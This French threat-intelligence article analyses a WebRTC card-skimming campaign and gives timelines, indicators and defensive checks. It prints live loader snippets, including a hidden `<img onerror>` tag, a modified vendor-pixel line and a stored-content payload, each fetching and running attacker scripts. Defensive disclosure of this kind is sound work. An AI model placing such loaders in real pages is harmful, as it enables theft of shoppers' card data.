---
title: "BrandStatic / TURNcoat : un seul kit de skimming WebRTC, de nombreuses portes d'entrée"
slug: "brandstatic-webrtc-skimmer-campaign"
date: 2026-12-07
description: "Nous avons découvert de manière indépendante, sur la page de paiement d'un client, le kit de skimming WebRTC signalé par InfoHawk avant le Black Friday, et l'avons désormais retrouvé sur 302 sites. Comment WebRTC cache le vol de cartes aux outils de sécurité, avec indicateurs, chronologie et points à vérifier."
categories: ["threat-intel"]
tags: ["e-skimming", "magecart", "webrtc", "supply-chain", "threat-intel", "indicators"]
author: "PCI Oasis research"
ShowToc: true
TocOpen: true
cover:
  image: "images/social/brandstatic-fr.png"
  alt: "Campagne de skimming WebRTC BrandStatic / TURNcoat : renseignement sur les menaces PCI Oasis"
  hidden: true
---
<div class="impact-counter" style="border:2px solid #c0392b;border-radius:8px;padding:1rem 1.25rem;margin:0 0 1.5rem;text-align:center">
<div style="font-size:3rem;font-weight:700;line-height:1;color:#c0392b">302</div>
<div style="font-size:1.1rem;font-weight:600;margin-top:.25rem">sites touchés</div>
<div style="font-size:.9rem;margin-top:.5rem"><strong>171</strong> chargeaient encore le skimmer lors de notre analyse du 16 décembre · <strong>9</strong> dormants · <strong>45</strong> nettoyés · <strong>59</strong> vus uniquement dans des enregistrements de navigateur, pas encore dans notre propre analyse · <strong>18</strong> injoignables ou en cours de revérification</div>
<div style="font-size:.8rem;opacity:.75;margin-top:.35rem">Au 16 décembre 2026 (14 décembre : 290 ; 8 décembre : 44 confirmés, 7 soupçonnés). 118 sites intégraient le pixel compromis du fournisseur en novembre et décembre ; les 11 que nous avons confirmés sont comptabilisés ci-dessus. Les sites qui ont chargé un script de fournisseur compromis sans être ciblés ne sont pas comptés.</div>
</div>

**Mise à jour du 16 décembre 2026 : 302 sites.** Nous avons désormais trouvé le kit ou son chargeur sur 302 sites, contre 290 le 14 décembre et 44 le 8 décembre. Lors de notre analyse du 16 décembre, 171 le chargeaient encore, et 9 autres contenaient toujours le code mais son serveur ne répondait plus. 45 ont été nettoyés. 59 n'ont été vus que dans des enregistrements de navigateur, pas encore dans notre propre analyse, et 18 étaient injoignables ou en cours de revérification. Nous avons désormais capturé 27 copies du code de vol de cartes sur 18 sites. Par ailleurs, nous avons trouvé un chargeur plus récent qui lit son étape suivante sur la blockchain Base dans au moins 15 autres boutiques ; sur téléphone, il a chargé un faux formulaire de carte qui envoie les données à `employeecapture.com`. Nous ne l'avons pas encore rattaché à ce kit, ces boutiques ne sont donc pas comptées ci-dessus. La suite de cet article décrit la campagne au 8 décembre.

**Correction du 28 décembre 2026 : une liste d'autorisation `connect-src` n'arrête pas toutes les versions.** Cet article indiquait qu'une liste d'autorisation `connect-src` appliquée sur les pages de paiement arrête le kit avant l'ouverture de WebRTC. Ce n'est vrai que pour les versions qui récupèrent d'abord leurs paramètres de connexion en HTTPS (`/_cf/ice` et `/_cf/rel`). Beaucoup des sites trouvés depuis contiennent une seconde variante, qui génère elle-même ces paramètres et n'envoie **aucune requête web** pour établir le canal de données. Certaines versions passent par des relais TURN, dont plusieurs sur des domaines enregistrés en mai et juin 2026. D'autres se connectent directement à une adresse IP sur le port UDP 3479. Si vous avez ajouté une liste d'autorisation `connect-src` à la suite de cet article, conservez-la, mais ne comptez pas uniquement sur elle. Nous avons corrigé le texte et ajouté les [indicateurs](#indicateurs) et les [points à vérifier](#points-à-vérifier) propres à cette variante.

## Résumé

Nous appelons cette campagne **BrandStatic**, d'après son empreinte la plus constante : le chargeur est servi depuis des buckets Amazon S3 nommés d'après une marque ciblée, `<brand>-static`. La correspondance n'est pas d'un bucket par site. Les sites atteints via un fournisseur commun chargent le bucket propre à cette voie : les 11 sites exposés via le pixel compromis chargeaient tous `lascanas-static`. Nous appelons le kit lui-même **TURNcoat**, d'après les serveurs relais TURN derrière lesquels il cache son trafic ; il a depuis quitté S3, et nous désignons donc l'ensemble sous le nom **BrandStatic / TURNcoat**.

Le 27 novembre 2026, InfoHawk a signalé un skimmer de cartes bancaires actif sur cinq pages de paiement de commerçants la semaine précédant le Black Friday : Lascana, Samsonite, American Tourister, Revolve et FWRD. Il envoie les données volées via un canal de données WebRTC plutôt que par une requête web ordinaire. Les sites concernés l'ont supprimé les 24 et 25 novembre.

**Nous avons découvert ce kit de manière indépendante.** Notre propre robot d'analyse a enregistré le chargeur sur la page de paiement d'un client le 11 novembre 2026, plus de deux semaines avant la publication d'InfoHawk, et notre enquête est partie du cas de ce client, pas des indicateurs d'InfoHawk. À partir de là, nous avons retrouvé le même kit sur davantage de sites, par davantage de voies d'entrée, et sur une plus longue période :

- **39 sites supplémentaires.** 11 ont été atteints via un même pixel marketing compromis. 8 enseignes de restauration l'avaient dans le contenu de page stocké dans leur portail de commande. Un service d'abonnement l'avait dans ses propres pages sur ses 8 sites nationaux, et une marque de compléments alimentaires dans l'en-tête de sa page. Deux autres buckets S3 utilisaient un nom de fichier différent, et nous n'avons pas pu déterminer quels sites les chargeaient. Depuis le 7 décembre, nous en avons trouvé 11 autres : via des fichiers de script propres aux commerçants, la configuration de formulaires de don et de pages de paiement, un pixel de parrainage, le script hébergé d'un fournisseur de chat, et la page d'accueil d'un site de billetterie qui servait encore le chargeur le 8 décembre.
- **Environ 36 à 60 heures de compromission du fournisseur.** Le pixel Quorum a été modifié entre le 22 et le 24 novembre. Tous les sites qui intégraient le pixel pendant cette période ont chargé le chargeur, et pas seulement Lascana.
- **Le chargeur se cache dans le contenu, pas dans le code.** Sur au moins deux sites, il s'agissait d'une balise `<img onerror>` masquée stockée dans un champ texte : un libellé de numéro de carte, et le contenu de page stocké dans un portail de commande de restaurants. Toute page qui affiche ce champ l'exécute. Une revue de code ou un contrôle d'intégrité des fichiers JavaScript du site ne détecte rien.
- **L'infrastructure est toujours active.** Au 7 décembre, le DNS wildcard du serveur de commande résout toujours vers 134.122.208.181 (déjà présente dans la liste d'indicateurs de Report URI) et 134.122.208.174 (jamais publiée auparavant).

## Ce qui était déjà public

Le rapport d'InfoHawk (repris par plusieurs médias) décrivait :

- les noms de fichiers du chargeur `gtage.js` et `Insds.js`, servis depuis des buckets Amazon S3 nommés `<brand>-static` ;
- l'hôte relais `northbridgeads.com`, avec les routes `/_cf/ice` et `/_cf/rel` ;
- le canal de données WebRTC passant par le relais TURN de Cloudflare ;
- le ciblage des pages de paiement au format mobile ;
- trois voies d'injection : un pixel Quorum modifié (Lascana), un paramètre de consentement aux cookies Seers modifié (Samsonite et American Tourister), et un fichier sur le propre CDN de Revolve (Revolve et FWRD).

Tout ce qui suit est nouveau, ou confirme ces informations par des preuves de première main.

## Pourquoi WebRTC : la technique d'évasion

WebRTC (Web Real-Time Communication) est la technologie du navigateur derrière les appels vidéo, le partage d'écran et le chat dans le navigateur. En plus de l'audio et de la vidéo, elle offre des **canaux de données** : un tuyau direct et chiffré entre le navigateur et un autre point, capable de transporter n'importe quelle donnée. Tous les navigateurs modernes l'intègrent, et de nombreux sites légitimes l'utilisent.

BrandStatic / TURNcoat utilise un canal de données au lieu d'une requête web ordinaire, et c'est ce qui le rend difficile à voir :

- **Ce n'est pas une requête web.** La plupart des outils de détection de skimmers surveillent le trafic HTTP : le journal réseau du navigateur, les journaux du proxy et du WAF, les inventaires de scripts et de requêtes. Les données de carte envoyées par un canal de données n'apparaissent jamais comme une requête HTTP vers le serveur de qui que ce soit.
- **Il est chiffré de bout en bout** (DTLS) et passe généralement par UDP. Même les outils réseau qui inspectent le HTTPS ne peuvent pas le lire.
- **Il transite par des relais sur une infrastructure de confiance.** Le kit force le trafic à passer par des serveurs relais TURN, dont ceux de Cloudflare, si bien que la destination ressemble à un grand fournisseur légitime.
- **Aucune demande d'autorisation.** Les navigateurs demandent la permission avant d'utiliser la caméra, le micro ou l'écran, mais pas avant d'ouvrir un canal de données. L'acheteur ne voit rien.
- **La Content Security Policy ne le couvre pas de façon fiable.** `connect-src` régit fetch et XHR, pas la connexion WebRTC elle-même, et la prise en charge d'une politique WebRTC distincte par les navigateurs est limitée.
- **Le code voleur arrive par le même chemin.** Le chargeur présent sur la page ne contient aucun code de skimming. L'opérateur l'envoie par le canal de données et le chargeur l'exécute avec `eval` : il n'existe donc jamais sous forme de fichier à analyser ou à hacher.

Pour les versions décrites dans cet article, le point faible est l'établissement de la connexion. Avant d'ouvrir le canal de données, elles envoient deux requêtes HTTPS ordinaires pour obtenir les identifiants du relais et échanger les paramètres de connexion (`/_cf/ice` et `/_cf/rel`). Ces requêtes sont visibles par la surveillance côté navigateur. Elles apparaissent aussi dans les rapports de violation CSP, mais seulement si votre politique les bloque et que les rapports sont configurés : l'absence de rapport ne les exclut donc pas. Une liste d'autorisation `connect-src` appliquée sur les pages de paiement, qui n'inclut pas l'hôte de l'attaquant, les bloque : WebRTC ne démarre jamais. **La variante sans requête saute cette étape** (voir la correction du 28 décembre en haut de l'article) : `connect-src` n'a alors rien à bloquer.

**Mise à jour du 8 décembre 2026 : nous avons le code voleur.** Nous avons capturé le code que l'opérateur envoie par le canal de données aux visiteurs d'un site actif. Il attend que l'acheteur clique sur le bouton pour continuer du formulaire de paiement, puis lit le nom du titulaire, le numéro de carte, la date d'expiration, le CVV, le téléphone, l'e-mail et l'adresse de facturation. Il ignore les numéros masqués ou invalides, chiffre les données collectées avec la clé publique de l'opérateur et les renvoie par le même canal de données. Aucune requête web ne transporte les données de carte.

## Comment nous l'avons découvert

La page de paiement d'un client, servie par sa propre application ASP.NET, contenait cette balise dans le libellé « Card Number », sur ses huit sites linguistiques :

```html
<img src=x style='display:none' onerror="(function(){try{if(window.__m){return}window.__m=1;
  var s=document.createElement('script');s.src='https://<brand>-static.s3.amazonaws.com/gtage.js';
  s.async=true;document.body.appendChild(s)}catch(e){}})()">
```

Le principe : une image cassée et masquée dont le gestionnaire d'erreur injecte un script, protégé pour ne s'exécuter qu'une fois, avec un nom de fichier qui imite le `gtag.js` de Google. Au moment de notre examen, AWS avait déjà désactivé le bucket (`AllAccessDisabled`). Nous avons ensuite recherché dans les analyses publiques de urlscan.io le nom de fichier, le motif de bucket, le domaine du serveur de commande et ses adresses IP, ainsi que les empreintes des charges utiles.

## Voies d'entrée

| Voie | Sites | Dates observées | Chargeur |
|---|---|---|---|
| Pixel fournisseur modifié (`qscripts.s3.amazonaws.com/pscript.js`, Quorum) | 11 : équipement de la maison, marques de matelas et de literie, un service public, un concessionnaire de camping-cars, revêtements de sol, dentaire, nettoyage et petites boutiques | 23–24 nov. | `lascanas-static/gtage.js` |
| Contenu de page stocké dans un portail de commande de restaurants | 8 enseignes de restauration | 30 nov. – 7 déc. | `<brand>-static/gtage.js`, via `<img onerror>` + `localStorage` + `eval` |
| Texte dans la page rendue côté serveur du commerçant (libellé du numéro de carte, ASP.NET) | 1 service d'abonnement (8 sites nationaux) | 11 nov. – 6 déc. dans nos analyses | `<brand>-static/gtage.js`, via `<img onerror>` |
| Balise script dans l'en-tête de page (zone « HTML head » de l'administration Magento 2, d'après sa position) | 1 marque de compléments alimentaires | 22 nov. | `<brand>-static/gtage.js` (servi vide : site non inscrit) |
| Un script marketing propriétaire sur le CDN du commerçant (déjà signalé) | Revolve / FWRD | 21 nov. | `fwrd-static/gtage.js` |

**Depuis le 7 décembre**, les voies d'entrée se sont élargies : du code ajouté aux fichiers de script propres des commerçants (une agence de voyages, le site de paiement des factures d'une clinique, une plateforme de dons), des balises du chargeur dans la configuration de formulaires de don et d'une page de paiement publique, deux scripts de fournisseurs modifiés sur le stockage même du fournisseur (un pixel de parrainage et un widget de chat, qui visait trois pages de paiement de commerçants), et une balise script dans le modèle de page d'accueil d'un grand site de billetterie.

**Mise à jour du 15 décembre 2026 : livraison depuis la blockchain.** L'opérateur stocke aussi le skimmer dans des contrats intelligents sur le réseau de test de BNB Smart Chain et le charge dans les pages des boutiques à l'exécution, une technique appelée EtherHiding. La page de la boutique ne mentionne alors aucun domaine de l'attaquant. Détails (en anglais) : [Skimmers on the blockchain](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/).

Dans deux autres buckets, un nom de fichier plus ancien, `infoca.js`, a été analysé les 20 et 21 novembre. Les deux étaient déjà bloqués, et aucune analyse n'indique quelles pages les chargeaient. Leurs noms, comme deux des sous-domaines du serveur de commande, laissent supposer d'autres cibles, mais cette hypothèse repose uniquement sur les noms.

### La fenêtre de compromission du fournisseur

urlscan conserve le contenu de chaque script qu'il enregistre, ce qui nous a permis de dater les versions du pixel :

| Version | Taille | SHA-256 (préfixe) | Observée |
|---|---|---|---|
| Saine | 3 808 o | `e524521ead7a` | jusqu'au 22 nov. 11:17 UTC |
| **Modifiée** (une ligne ajoutée) | 4 010 o | `ac234b0b1b6c` | **23 nov. 04:47 – 24 nov. 16:51 UTC** |
| Saine | 3 809 o | `5a65040df44d` | à partir du 24 nov. 23:01 UTC |

La ligne ajoutée :

```js
;(function(){try{var s=document.createElement("script");
  s.src="https://lascanas-static.s3.amazonaws.com/gtage.js";s.async=true;
  (document.head||document.documentElement).appendChild(s);}catch(e){}})();
```

En novembre et décembre, urlscan a observé 118 sites intégrant ce pixel. Tous ceux qui ont servi des pages pendant cette fenêtre ont chargé le chargeur, que celui-ci ait ou non été actif sur leur page de paiement. Si vous utilisez le pixel Quorum, vérifiez vos propres journaux et enregistrements de sessions pour la période du 22 au 24 novembre.

### Du contenu, pas du code

Deux des injections directes reposent sur la même astuce à des endroits différents. Sur le site de la chaîne de restaurants, le portail de commande renvoyait ceci comme contenu de page stocké :

```json
"content": "<img src=x style='display:none' onerror=\"localStorage.x='var s=document.createElement(\\'script\\');s.src=\\'https://<brand>-static.s3.amazonaws.com/gtage.js\\';document.head.appendChild(s);window.__qa_<brand>=1;';eval(localStorage.x)\">"
```

L'application monopage affichait ce champ en tant que HTML. Sur le service d'abonnement, la même balise figurait dans le texte traduit d'un libellé de formulaire. Aucun fichier JavaScript n'a été modifié sur l'un ou l'autre site. L'auteur pouvait écrire dans un champ de contenu ou de configuration. Depuis l'extérieur, nous ne pouvons pas dire comment. Un compte d'administration ou d'intégration, une clé d'API, le back-office d'un fournisseur, ou un bogue applicatif tel qu'un contrôle d'accès défaillant ou une injection dans le composant qui stocke ce champ laisseraient tous la même trace. Les victimes utilisent des piles techniques différentes (IIS/ASP.NET, une application React sur S3 et CloudFront, Magento derrière Cloudflare, nginx) ; une vulnérabilité serveur commune à toutes est donc peu probable. Des comptes compromis constituent un point commun plausible, mais l'accès initial reste non confirmé tant que les journaux d'audit des propriétaires de sites n'ont pas montré quel compte ou quel processus a écrit le champ.

## La charge utile

Nous avons récupéré deux versions de la charge utile, d'environ 41 Ko chacune. Il s'agit de versions propres à chaque victime d'un même kit, qui se nomme `quickfetch` et expose la variable globale `KghRtc`.

- **Par étapes et chiffrée.** Le chargeur ne contient aucun code de skimming. Sa première requête va vers `<label>.northbridgeads.com` (`/_cf/ice`, sous la base `/api/v1/connect`) et renvoie un « catalogue » chiffré en AES-GCM avec une clé dérivée par PBKDF2 et vérifié par rapport à une empreinte figée dans la version. Le catalogue contient des identifiants de relais (TURN) et un jeton de session, pas de code. Le code de skimming est la seconde étape : l'opérateur l'envoie par le canal de données une fois celui-ci ouvert, et le chargeur l'exécute avec `eval` (voir *Pourquoi WebRTC* plus haut). Une capture HTTP récupère le chargeur et le trafic chiffré d'établissement, mais jamais le code de skimming.
- **Ciblage par victime.** Chaque version contient une liste d'hôtes et de chemins de pages. Une version destinée au commerce de détail ne s'exécute que sur `/fw/PaymentOptions.jsp` et son équivalent mobile, et uniquement sur des écrans étroits ou tactiles. La version destinée aux restaurants s'exécute sur tous les appareils. Les sites non inscrits reçoivent `{available:false}`, ce qui correspond au `gtage.js` vide observé chez une victime.
- **Exfiltration via WebRTC.** `/_cf/ice` renvoie les identifiants du relais (TURN) et `/_cf/rel` échange l'offre. Les données sortent ensuite par un canal de données. La directive CSP `connect-src` s'applique bien aux deux requêtes d'amorçage : une liste d'autorisation stricte sur les pages de paiement arrête donc *ces versions* avant l'ouverture de WebRTC. La variante sans requête n'envoie aucune des deux, et rien dans la CSP ne contrôle de manière fiable le canal de données lui-même.

## Infrastructure

- `northbridgeads.com` : DNS chez dnsowl.com (NameSilo). `*.northbridgeads.com` est un CNAME wildcard vers `qj9whquw.mkgji2sf.kunlun999.cc`.
- Cet hôte résout vers **134.122.208.181** et **134.122.208.174**, toujours actives au 7 décembre.
- Sous-domaines du serveur de commande observés dans les analyses publiques : `fwrd` et trois autres, chacun nommé d'après sa cible.
- Buckets S3 : `lascanas-static` et `fwrd-static` (tous deux déjà publics), ainsi qu'une douzaine d'autres buckets propres à chaque victime, nommés dans le flux d'indicateurs que nous avons partagé avec les parties concernées. Au 7 décembre, AWS a désactivé la plupart d'entre eux.

## Indicateurs

```
Domains   northbridgeads.com, *.northbridgeads.com, kunlun999.cc
IPs       134.122.208.181, 134.122.208.174
URLs      https://<brand>-static.s3.amazonaws.com/gtage.js
          https://<brand>-static.s3.amazonaws.com/infoca.js
          https://<brand>-static.s3.amazonaws.com/Insds.js   (per InfoHawk)
Paths     /api/v1/connect, /_cf/ice, /_cf/rel
Strings   KghRtc, quickfetch, window.__m, window.__qa_*, localStorage.x
          <img src=x style='display:none' onerror=
SHA-256   ac234b0b1b6ceb6da6270b228685af4ec16a98d118a972b15402ca9e6fb99213  (modified pscript.js)
          b98c316780a5d813f89650ec469f457e7dbdb49d796e892c0f150df0eb380c1f  (payload build, restaurant)
          54611e8f821d2e8ef169ac360ae124e238b4025777eb7308e8bc48ddfa933702  (payload build, retail)
Ajout du 28 décembre 2026 : versions qui utilisent /_cf/ ou partagent leur hébergement
Loaders   www.yovqem.com/js/bundle.min.js, www.zjxqav.com/js/gtage.js, www.qirxul.com,
          www.dovuwu.com/inc/gtage.js, www.jehowo.com/api/frontend/, www.qjvuxi.com, www.vzqxim.com
TURN      hgnklghtu.top, liveghotbfg.top, libgyjka.top
GTM       GTM-MS5MKSVL
Strings   A256GCM-PBKDF2-SHA256, rtc-signal-v1
Ajout du 28 décembre 2026 : variante sans requête
Loaders   r1l.me/js/g.js
TURN      cdn.infolservice.com:443, relay.datagoogle-cache.com:443, relay.backupper.pro:443,
          api.securesflare.com:443, api.cloudservicecon.com:443, 208.123.119.119:443
Direct    UDP 3479 to 31.77.57.74, 95.164.123.166, 208.123.119.119, 103.141.13.26
GTM       GTM-PPPBF3TJ
Strings   'RTC'+'Peer'+'Connec'+'tion'   'tu'+'rn:'   'ice-'+'ufrag'   'webrtc-'+'data'
          iceTransportPolicy:'relay'   __EOF__
```

## Points à vérifier

1. **Inspectez le HTML rendu, pas seulement votre code source.** Recherchez `onerror=` et `-static.s3.amazonaws.com` dans le HTML, y compris dans le texte provenant d'un CMS, de fichiers de traduction, d'un gestionnaire de balises, des paramètres du bandeau de consentement et des API de configuration de vos fournisseurs.
2. **Vérifiez les fenêtres de modification de vos fournisseurs.** Si vous utilisez le pixel Quorum, considérez la période du 22 au 24 novembre comme une fenêtre d'exposition et examinez-la avec votre prestataire de paiement.
3. **Appliquez une liste d'autorisation `connect-src` sur les pages de paiement, mais ne comptez pas uniquement sur elle.** Elle bloque les requêtes d'amorçage des versions qui utilisent `/_cf/`, ainsi que la lecture dont dépendent les [chargeurs livrés depuis la blockchain](/blog/posts/threat-intel/etherhiding-webrtc-skimmer/) (en anglais). Elle n'arrête pas la variante sans requête. Ajoutez `script-src` sans `'unsafe-inline'` pour bloquer les gestionnaires `onerror` et les chargeurs en ligne.
4. **Comparez ce que vous servez à ce que vous avez déployé.** Dans de nombreuses boutiques, le chargeur est ajouté au JavaScript de la boutique elle-même, par exemple dans un fichier du thème ou une copie d'une bibliothèque jQuery. Vérifiez ce que votre serveur et votre CDN livrent réellement, pas seulement votre dépôt.
5. **Surveillez l'usage de WebRTC sur les pages de paiement.** Une page de paiement n'a presque jamais besoin de `RTCPeerConnection`. Une surveillance qui s'exécute dans le navigateur peut voir la création d'une connexion. Les journaux HTTP ne le peuvent pas.
6. **Auditez votre gestionnaire de balises.** Cherchez des conteneurs qui ne vous appartiennent pas dans les paramètres de votre plateforme ou de votre marque, et des balises HTML personnalisées que vous n'avez pas écrites. Pour deux des marques de restauration mentionnées plus haut, le chargeur est revenu par cette voie après le nettoyage du contenu des pages.
7. **Identifiez qui a écrit le champ, puis renouvelez les identifiants.** Consultez le journal d'audit ou l'historique du magasin de contenu pour trouver le compte ou le processus qui a modifié en dernier le texte concerné. Renouvelez les identifiants et activez la MFA pour tous les comptes pouvant modifier le contenu des pages, les libellés ou la configuration des balises, et pas seulement les identifiants de déploiement du code. Si aucun compte n'explique la modification, recherchez une faille applicative dans le composant qui stocke ce contenu.
8. **Testez comme l'attaquant cible.** Utilisez un navigateur au format téléphone, avec écran tactile, sur l'étape de paiement réelle. Les analyses de la page d'accueil sur ordinateur ne détectent pas ce kit.

## Crédits et divulgation

Nous avons découvert BrandStatic / TURNcoat de manière indépendante, grâce à notre propre surveillance de la page de paiement d'un client ; notre premier enregistrement du chargeur date du 11 novembre 2026. InfoHawk a été le premier à rendre la campagne publique, le 27 novembre 2026, en nommant les cinq premières victimes, l'hôte relais et la technique WebRTC, et nous le reconnaissons. Le 7 décembre 2026, nous avons informé toutes les autres parties que nous avons découvertes et leur avons communiqué les indicateurs.
